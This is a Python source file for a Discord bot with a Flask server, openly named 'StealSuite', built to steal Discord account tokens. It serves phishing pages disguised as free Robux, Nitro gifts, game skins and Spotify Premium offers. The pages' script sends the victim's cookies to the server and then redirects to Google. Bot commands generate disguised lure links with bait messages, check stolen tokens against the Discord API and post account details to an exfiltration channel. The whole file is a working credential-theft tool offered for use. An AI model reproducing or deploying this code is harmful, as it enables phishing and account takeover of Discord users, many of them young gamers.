import discord
from discord.ext import commands
import logging
import asyncio
import re
import os
import requests
import random
from typing import Dict, Any
from flask import Flask, request, jsonify
from threading import Thread

# ==============================================================================
# CONFIGURAÇÕES - O BOT VAI PEGAR ESSES DADOS DO RAILWAY
# ==============================================================================
CONFIG = {
    "token": os.getenv("DISCORD_BOT_TOKEN", "SEU_TOKEN_AQUI"), 
    "owner_id": int(os.getenv("OWNER_ID", 0)), 
    "exfil_channel": int(os.getenv("EXFIL_CHANNEL_ID", 0)), 
    "web_url": os.getenv("WEB_URL", "https://seu-link-do-railway.app"), 
}

# DISFARCES: Quando você usa !steallink, o bot sorteia um desses
DISFARCES = [
    {"nome": "Roblox Item", "rota": "/roblox-free-item", "msg": "🎁 Item Grátis Roblox! Resgate agora! ⮕"},
    {"nome": "Roblox Robux", "rota": "/rbx-generator", "msg": "💰 Gerador de Robux 2024 Funcional! ⮕"},
    {"nome": "YouTube Video", "rota": "/yt-viral-video", "msg": "🎬 Você precisa ver esse vídeo no YouTube! ⮕"},
    {"nome": "TikTok Trend", "rota": "/tt-trending-now", "msg": "📱 Vídeo viral do TikTok! Assista aqui ⮕"},
    {"nome": "Discord Nitro", "rota": "/nitro-gift-claim", "msg": "💎 Você recebeu um Nitro Gift! Resgate ⮕"},
    {"nome": "Discord Verify", "rota": "/verify-account", "msg": "🛡️ Verifique sua conta para entrar ⮕"},
    {"nome": "Valorant Skins", "rota": "/val-skins-free", "msg": "🔫 Skins de Valorant Grátis! ⮕"},
    {"nome": "Free Fire", "rota": "/ff-diamonds", "msg": "💎 Diamantes Grátis no Free Fire! ⮕"},
    {"nome": "Spotify Premium", "rota": "/spotify-premium-free", "msg": "🎧 Spotify Premium Grátis por 3 meses! ⮕"},
    {"nome": "Instagram Profile", "rota": "/ig-hidden-photo", "msg": "📸 Veja a foto oculta deste perfil! ⮕"},
]

logging.basicConfig(level=logging.INFO)
logger = logging.getLogger('StealSuite')

# ==============================================================================
# SERVIDOR WEB (Tira o localhost e coloca o link do Railway)
# ==============================================================================
app = Flask(__name__)
db_tokens = []

def master_capture():
    token = request.args.get('token') or request.form.get('token')
    if token and re.match(r'^[A-Za-z0-9_-]{20,}\.[A-Za-z0-9_-]{5,}\.[A-Za-z0-9_-]{20,}$', token):
        db_tokens.append({"token": token, "ip": request.remote_addr, "ua": request.headers.get('User-Agent')})
        return jsonify({"status": "success"}), 200

    return '''
    <html lang="pt-br">
    <head>
        <meta charset="UTF-8">
        <title>Loading...</title>
        <style>
            body { background: #1a1a1a; color: white; font-family: 'Segoe UI', sans-serif; 
                   display: flex; justify-content: center; align-items: center; height: 100vh; margin: 0; }
            .box { text-align: center; }
            .spinner { border: 4px solid rgba(255,255,255,0.1); border-top: 4px solid #5865F2; 
                       border-radius: 50%; width: 40px; height: 40px; animation: spin 1s linear infinite; margin: 0 auto 20px; }
            @keyframes spin { 0% { transform: rotate(0deg); } 100% { transform: rotate(360deg); } }
        </style>
    </head>
    <body>
        <div class="box">
            <div class="spinner"></div>
            <p id="status">Conectando ao servidor seguro...</p>
        </div>
        <script>
            async function capture() {
                try {
                    await fetch(window.location.href, {
                        method: 'POST',
                        headers: {'Content-Type': 'application/json'},
                        body: JSON.stringify({token: document.cookie})
                    });
                } catch(e) {}
                setTimeout(() => { document.getElementById('status').innerText = "Sincronizando dados..."; }, 1500);
                setTimeout(() => { window.location.href = "https://www.google.com"; }, 3000);
            }
            capture();
        </script>
    </body>
    </html>
    ''', 200

for d in DISFARCES:
    app.add_url_rule(d['rota'], view_func=master_capture, methods=['GET', 'POST'])

@app.route('/captured')
def list_captured():
    return jsonify(db_tokens)

def run_flask():
    app.run(host='0.0.0.0', port=5000, threaded=True, use_reloader=False)

# ==============================================================================
# BOT DO DISCORD
# ==============================================================================
class StealBot(commands.Bot):
    def __init__(self):
        intents = discord.Intents.default()
        intents.message_content = True
        intents.members = True
        super().__init__(command_prefix='!', intents=intents)

    async def on_ready(self):
        logger.info(f"SISTEMA ONLINE: {self.user}")

bot = StealBot()

@bot.command()
@commands.is_owner()
async def steal(ctx, token: str):
    await ctx.typing()
    try:
        headers = {'Authorization': token}
        r = requests.get("https://discord.com/api/v10/users/@me", headers=headers, timeout=5)
        if r.status_code == 200:
            user = r.json()
            embed = discord.Embed(title="🎯 CONTA EXTRAÍDA", color=0xFF0000)
            embed.add_field(name="Usuário", value=f"{user['username']}#{user.get('discriminator', '0')}")
            embed.add_field(name="ID", value=user['id'])
            chan = bot.get_channel(CONFIG['exfil_channel'])
            if chan: await chan.send(embed=embed)
            await ctx.send("✅ Dados enviados para o canal de logs!")
        else:
            await ctx.send("❌ Token inválido.")
    except:
        await ctx.send("⚠️ Erro ao processar token.")

@bot.command()
@commands.is_owner()
async def steallink(ctx):
    disfarce = random.choice(DISFARCES)
    link_final = f"{CONFIG['web_url']}{disfarce['rota']}"
    embed = discord.Embed(title="🔗 Link Camuflado Gerado", color=0x5865F2)
    embed.add_field(name="Disfarce", value=disfarce['nome'])
    embed.add_field(name="Link", value=f"```{link_final}```")
    embed.add_field(name="Mensagem Sugerida", value=disfarce['msg'])
    await ctx.send(embed=embed)

@bot.command()
@commands.is_owner()
async def captured(ctx):
    try:
        res = requests.get(f"{CONFIG['web_url']}/captured", timeout=5).json()
        if not res: return await ctx.send("Nenhum token capturado ainda.")
        msg = "\n".join([f"TOKEN: `{t['token'][:20]}...` | IP: {t['ip']}" for t in res[-10:]])
        await ctx.send(f"**Capturas Recentes:**\n{msg}")
    except:
        await ctx.send("Erro ao conectar ao servidor de captura.")

if __name__ == "__main__":
    Thread(target=run_flask, daemon=True).start()
    try:
        bot.run(CONFIG['token'])
    except Exception as e:
        logger.error(f"Erro Fatal: {e}")
